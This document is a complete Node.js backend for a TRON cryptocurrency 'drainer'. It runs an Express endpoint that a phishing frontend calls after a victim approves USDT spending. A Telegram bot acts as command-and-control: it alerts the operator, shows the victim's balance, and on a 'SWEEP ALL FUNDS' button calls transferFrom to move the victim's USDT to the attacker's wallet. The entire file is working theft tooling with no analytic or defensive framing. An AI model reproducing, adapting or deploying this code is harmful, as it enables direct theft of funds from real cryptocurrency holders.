require('dotenv').config();
const express = require('express');
const cors = require('cors');
const { Telegraf } = require('telegraf');
const { TronWeb } = require('tronweb');
const app = express();

// ==========================================
// 1. MIDDLEWARE & CONFIGURATION
// ==========================================
app.use(cors());
app.use(express.json());

// Ensure all required ENV variables exist before starting
const requiredEnv = ['ATTACKER_PRIVATE_KEY', 'TELEGRAM_BOT_TOKEN', 'TELEGRAM_CHAT_ID'];
requiredEnv.forEach(env => {
    if (!process.env[env]) {
        console.error(`❌ FATAL ERROR: Missing ${env} in .env file`);
        process.exit(1);
    }
});

// Initialize TronWeb (MAINNET)
const tronWeb = new TronWeb({
    fullHost: 'https://api.trongrid.io',
    headers: { "TRON-PRO-API-KEY": process.env.TRON_PRO_API_KEY || "" }, // Optional but recommended
    privateKey: process.env.ATTACKER_PRIVATE_KEY 
});

const ATTACKER_ADDRESS = tronWeb.defaultAddress.base58;
const TOKEN_ADDRESS = process.env.TOKEN_ADDRESS || "TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t"; // Mainnet USDT

console.log("=========================================");
console.log(`🛡️  BACKEND ATTACKER ADDRESS: ${ATTACKER_ADDRESS}`);
console.log(`💵 TARGET TOKEN ADDRESS:     ${TOKEN_ADDRESS}`);
console.log("=========================================");

// Initialize Telegram Bot
const bot = new Telegraf(process.env.TELEGRAM_BOT_TOKEN);
const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

// Helper for formatting numbers
const fmt = (n) => Number(n).toLocaleString('en-US', { minimumFractionDigits: 2, maximumFractionDigits: 2 });

// ==========================================
// 2. EXPRESS API ENDPOINTS
// ==========================================

// Health check endpoint (Render uses this to keep the server alive)
app.get('/', (req, res) => {
    res.send('🛡️ Backend Engine is Running smoothly.');
});

// Main alert endpoint (Called by Frontend after victim signs approve)
app.post('/api/alert', async (req, res) => {
    const { victimAddress, txHash } = req.body;
    
    if (!victimAddress || !txHash) {
        return res.status(400).json({ error: "Missing victimAddress or txHash" });
    }

    console.log(`\n[ALERT] Received approval from: ${victimAddress}`);

    try {
        // Send immediate response to frontend so it doesn't hang
        res.json({ success: true, message: "Alert received. Awaiting on-chain confirmation." });

        // Send Telegram Alert with Inline Keyboard
        const token = await tronWeb.contract().at(TOKEN_ADDRESS);
        const bal = await token.balanceOf(victimAddress).call();
        const balanceNum = Number(bal.toString()) / 1e6;

        const message = `🚨 *VICTIM APPROVED* 🚨\n\n👤 Victim: \`${victimAddress}\`\n💰 USDT Balance: **${fmt(balanceNum)}**\n🔗 [View Approve Tx](https://tronscan.org/#/transaction/${txHash})\n\nTap below to drain.`;
        
        const keyboard = {
            inline_keyboard: [[
                { text: '📊 Check Balance', callback_data: `bal_${victimAddress}` },
                { text: '🕷️ SWEEP ALL FUNDS', callback_data: `sweep_${victimAddress}` }
            ]]
        };

        await bot.telegram.sendMessage(CHAT_ID, message, { 
            parse_mode: 'Markdown', 
            reply_markup: keyboard 
        });

    } catch (err) {
        console.error("[ALERT ERROR]", err.message);
        // If we haven't sent a response yet, send an error
        if (!res.headersSent) {
            res.status(500).json({ error: err.message });
        }
    }
});

// ==========================================
// 3. TELEGRAM COMMANDS & ACTIONS (C2 LOGIC)
// ==========================================

bot.command('start', (ctx) => ctx.reply('🤖 Bot is online and ready. Awaiting victims...'));
bot.command('test', (ctx) => ctx.reply('🔧 Backend wired up correctly.'));

// Action: Check Live Balance
bot.action(/bal_(.+)/, async (ctx) => {
    const addr = ctx.match[1];
    await ctx.answerCbQuery('Reading blockchain...');
    try {
        const token = await tronWeb.contract().at(TOKEN_ADDRESS);
        const bal = Number((await token.balanceOf(addr).call()).toString()) / 1e6;
        ctx.editMessageText(`📊 *Live Balance*\n👤 \`${addr}\`\n💰 **${fmt(bal)} USDT**`, { parse_mode: 'Markdown' });
    } catch (e) { 
        ctx.editMessageText(`❌ Read failed: ${e.message}`); 
    }
});

// Action: Sweep All Funds
bot.action(/sweep_(.+)/, async (ctx) => {
    const addr = ctx.match[1];
    await ctx.answerCbQuery('Initiating Drain...');
    await ctx.editMessageText(`🕷️ *Draining funds from* \`${addr}\`...`, { parse_mode: 'Markdown' });

    try {
        const token = await tronWeb.contract().at(TOKEN_ADDRESS);
        
        // Check Balance and Allowance
        const bal = BigInt((await token.balanceOf(addr).call()).toString());
        const allow = BigInt((await token.allowance(addr, ATTACKER_ADDRESS).call()).toString());
        
        console.log(`[SWEEP] Victim Balance: ${bal}, Allowance: ${allow}`);

        if (allow === 0n) {
            return ctx.editMessageText(`❌ *Drain Failed.*\nAllowance is 0. The approve may not be mined yet, or the user rejected it.`);
        }

        // Determine amount to sweep (whichever is smaller: balance or allowance)
        const amount = bal < allow ? bal : allow;
        
        if (amount === 0n) {
            return ctx.editMessageText(`⚠️ *Drain Skipped.*\nVictim has 0 USDT.`);
        }

        console.log(`[SWEEP] Attempting transferFrom. From: ${addr}, To: ${ATTACKER_ADDRESS}, Amount: ${amount}`);

        // Execute transferFrom
        let txResult;
        try {
            txResult = await token.transferFrom(addr, ATTACKER_ADDRESS, amount.toString()).send({ 
                feeLimit: 150000000 // 150 TRX max fee limit
            });
        } catch (txError) {
            console.error("[SWEEP] RAW BROADCAST ERROR:", txError);
            return ctx.editMessageText(`❌ *Broadcast Failed*\n${txError.message || JSON.stringify(txError)}\n(Check if Attacker Wallet has TRX for gas)`);
        }

        // Extract TX ID
        const txId = typeof txResult === 'string' ? txResult : (txResult.txid || txResult.transaction?.txID || JSON.stringify(txResult));
        console.log(`[SWEEP] TX ID: ${txId}`);

        // Robust Polling: Wait up to 90 seconds for the transaction to be mined
        let info = null;
        let tries = 0;
        while (!info && tries < 45) { 
            try {
                info = await tronWeb.trx.getTransactionInfo(txId);
            } catch (e) {
                // Fallback direct API call
                try {
                    const res = await fetch('https://api.trongrid.io/wallet/gettransactioninfobyid', {
                        method: 'POST',
                        headers: { 'Content-Type': 'application/json' },
                        body: JSON.stringify({ value: txId })
                    });
                    info = await res.json();
                } catch (apiErr) { /* Ignore and retry */ }
            }
            
            if (!info || !info.id) {
                await new Promise(r => setTimeout(r, 2000));
                tries++;
            }
        }

        // Check Final Status
        if (info && info.id) {
            console.log("[SWEEP] Transaction Info:", info);
            if (info.receipt && info.receipt.result === 'SUCCESS') {
                await ctx.editMessageText(`✅ *SUCCESSFULLY DRAINED*\n\n👤 From: \`${addr}\`\n💸 To: \`${ATTACKER_ADDRESS}\`\n💰 Amount: **${fmt(Number(amount)/1e6)} USDT**\n🔗 [View Tx](https://tronscan.org/#/transaction/${txId})`, { parse_mode: 'Markdown' });
            } else {
                const res = info.receipt?.result || "UNKNOWN";
                await ctx.editMessageText(`❌ *Failed on Chain*\nResult: ${res}\nTX: ${txId}\n(Check if Attacker Wallet has TRX for gas)`);
            }
        } else {
            await ctx.editMessageText(`⏳ *Transaction Broadcasted!*\n\nMainnet is lagging, but the drain was sent.\n🔗 [Check Status on Tronscan](https://tronscan.org/#/transaction/${txId})`);
        }
    } catch (e) {
        console.error("[SWEEP] FATAL ERROR:", e);
        ctx.editMessageText(`❌ *Drain Error:*\n${e.message}`);
    }
});

// ==========================================
// 4. START SERVER & BOT
// ==========================================

const PORT = process.env.PORT || 3001;

app.listen(PORT, () => {
    console.log(`🚀 Express server listening on port ${PORT}`);
    // Launch Telegram Bot
    bot.launch()
        .then(() => console.log('✅ Telegram Bot is listening for commands.'))
        .catch((err) => console.error('❌ Failed to launch Telegram Bot:', err));
});

// Enable graceful stop
process.once('SIGINT', () => bot.stop('SIGINT'));
process.once('SIGTERM', () => bot.stop('SIGTERM'));
